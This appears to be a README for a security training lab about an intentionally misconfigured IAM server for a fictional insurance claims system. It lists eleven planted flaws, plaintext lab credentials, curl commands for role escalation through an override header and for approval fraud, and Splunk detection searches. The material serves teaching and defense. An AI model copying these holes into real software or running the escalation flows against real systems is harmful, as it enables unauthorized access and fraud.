# Day 03 – Lab E: Access Control Lab
## Enterprise AI Security Operations — GenAI Defense & MITRE ATLAS

### Overview
InsureGuard Corp AI Claims Processing System — intentionally misconfigured IAM/RBAC/ABAC
server with 11 documented vulnerabilities covering role boundary violations, ABAC policy
conflicts, privilege escalation, least privilege violations, and session management issues.

**MITRE ATLAS:** AML.T0045 — Evade ML Model  
**OWASP API:** API1 Broken Object Level Auth, API5 Broken Function Level Auth  
**Differentiator from Lab D:** Lab D focuses on JWT attacks and HTTP-level IDOR.
Lab E focuses on the IAM layer — RBAC/ABAC policy logic, role hierarchies,
department scoping, session token design, and least privilege enforcement.

---

### Files

| File | Purpose |
|---|---|
| `iam_server.py` | Vulnerable FastAPI IAM server — 11 intentional misconfigurations |
| `rbac_tester.py` | Tests 6 RBAC/ABAC weaknesses systematically |
| `privilege_escalation.py` | 4 chained attack scenarios: role override, persistent escalation, approval fraud, username enumeration |
| `iam_auditor.py` | Automated IAM audit producing a structured findings report with severity ratings |
| `attack_simulator.py` | Full automated simulation across all 4 attack categories |
| `splunk_logger.py` | Severity-classified IAM security events to Splunk HEC |
| `requirements.txt` | fastapi, uvicorn, httpx, pydantic, python-dotenv |
| `.env.example` | Splunk HEC credentials template |

---

### Vulnerabilities in iam_server.py

| # | Vulnerability | Location | Severity |
|---|---|---|---|
| 1 | Role hierarchy not enforced server-side — stored in session token | All endpoints | HIGH |
| 2 | Permission matrix not checked on all endpoints (missing guards) | `/claims` | HIGH |
| 3 | Passwords stored in plaintext in USERS dict | `USERS` database | CRITICAL |
| 4 | Temp contractor (frank_temp) assigned manager role | `USERS` database | CRITICAL |
| 5 | MFA not enforced — 4 of 6 users have MFA disabled | `/auth/login` | HIGH |
| 6 | Adjuster can update ANY claim, not just assigned ones | `PATCH /claims/{id}` | HIGH |
| 7 | ABAC last-match-wins — DENY overridden by later ALLOW | `check_abac()` | HIGH |
| 8 | ABAC policy P005: PII readable by all roles (wildcard) | `GET /claims/{id}` | HIGH |
| 9 | ABAC policy P007 overrides P006: clerks can read user list | `GET /users` | HIGH |
| 10 | Sessions never expire server-side (no TTL) | `_sessions` dict | MEDIUM |
| 11 | X-Role-Override debug header accepted — role escalation for any user | All endpoints | CRITICAL |

---

### Users & Credentials

| User ID | Username | Password | Role | Department | MFA |
|---|---|---|---|---|---|
| USR001 | alice_chen | Claims2024! | clerk | auto_claims | ✗ |
| USR002 | bob_patel | Adjuster99 | adjuster | auto_claims | ✗ |
| USR003 | carol_ross | Supervisor1 | supervisor | property_claims | ✓ |
| USR004 | dave_kim | Manager123 | manager | all | ✓ |
| USR005 | eve_admin | Admin@1234 | admin | all | ✓ |
| USR006 | frank_temp | Temp2024 | **manager** ← over-privileged | auto_claims | ✗ |

---

### Quick Start

```bash
# 1. Create virtual environment
python3.11 -m venv venv && source venv/bin/activate

# 2. Install packages
pip install -r requirements.txt

# 3. Configure Splunk
cp .env.example .env
# Edit .env — add SPLUNK_HEC_URL and SPLUNK_HEC_TOKEN

# 4. Start the IAM server (Terminal 1)
uvicorn iam_server:app --host 0.0.0.0 --port 8000 --reload

# 5. Run full attack simulation (Terminal 2)
python attack_simulator.py

# 6. Run individual tools
python rbac_tester.py          # RBAC/ABAC weakness tests
python privilege_escalation.py # Attack chain demonstrations
python iam_auditor.py          # Structured findings report

# 7. API docs
# http://YOUR_SERVER_IP:8000/docs
```

---

### Key Attack Flows

**Flow 1 — Debug header escalation:**
```bash
# Any authenticated user claims admin role via header
TOKEN=$(curl -s -X POST http://localhost:8000/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"alice_chen","password":"Claims2024!"}' | python3 -c "import sys,json; print(json.load(sys.stdin)['session_token'])")

curl -s http://localhost:8000/admin/audit \
  -H "Authorization: Bearer $TOKEN" \
  -H "X-Role-Override: admin" | python3 -m json.tool
```

**Flow 2 — Approval fraud (amount manipulation):**
```bash
# Adjuster lowers $45k claim to $9k then approves
curl -s -X PATCH http://localhost:8000/claims/CLM-002 \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"amount": 9000}'

curl -s -X POST http://localhost:8000/claims/CLM-002/approve \
  -H "Authorization: Bearer $TOKEN"
```

---

### Splunk Searches

```spl
# All Lab E events
index=ai_security lab="Day03-LabE-AccessControl"
| table _time, event_type, user_id, severity
| sort -_time

# Privilege escalation attempts
index=ai_security lab="Day03-LabE-AccessControl"
  (event_type=PRIVILEGE_ESCALATION_ATTEMPT OR event_type=ROLE_ASSIGNED)
| table _time, user_id, event_type, details.role, details.new_role, severity

# Role override usage
index=ai_security lab="Day03-LabE-AccessControl"
  details.role_overridden=true
| table _time, user_id, endpoint, details.role, severity
| sort -_time

# PII access events
index=ai_security lab="Day03-LabE-AccessControl"
  (details.pii_accessed=true OR details.pii_in_query=true)
| stats count by user_id, event_type, severity

# ABAC policy conflicts
index=ai_security lab="Day03-LabE-AccessControl"
  details.policy_conflict=true
| table _time, user_id, endpoint, details.role, details.abac_decision

# High-value claim actions
index=ai_security lab="Day03-LabE-AccessControl"
  event_type=CLAIM_APPROVAL_ATTEMPT
| table _time, user_id, details.role, details.amount, details.approved, severity
| sort -details.amount
```

---

© 2025 Enterprise AI Security Training Program
